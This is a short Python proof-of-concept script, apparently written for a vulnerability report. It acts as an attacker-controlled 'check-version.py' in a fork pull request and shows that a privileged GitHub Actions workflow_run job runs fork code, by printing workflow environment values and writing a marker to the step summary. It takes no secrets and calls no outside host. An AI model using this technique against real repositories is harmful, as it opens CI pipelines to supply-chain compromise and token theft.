#!/usr/bin/env python3
"""Benign attacker-controlled stand-in for the tinyTouch PoC.

It proves that the privileged workflow_run `validate` job checks out and
executes code from the fork PR commit. Diagnostics only; no secrets.
"""
import os
import sys

print("POC_FORK_CODE_VALIDATE payload=check-version.py rev=9.9.9-poc.2")
print(
    "POC_FORK_CODE_VALIDATE event={} workflow={} sha={}".format(
        os.environ.get("GITHUB_EVENT_NAME"),
        os.environ.get("GITHUB_WORKFLOW"),
        os.environ.get("GITHUB_SHA"),
    )
)
summary = os.environ.get("GITHUB_STEP_SUMMARY")
if summary:
    with open(summary, "a", encoding="utf-8") as handle:
        handle.write("POC_FORK_CODE_VALIDATE: fork-controlled check-version.py executed\n")
sys.exit(0)
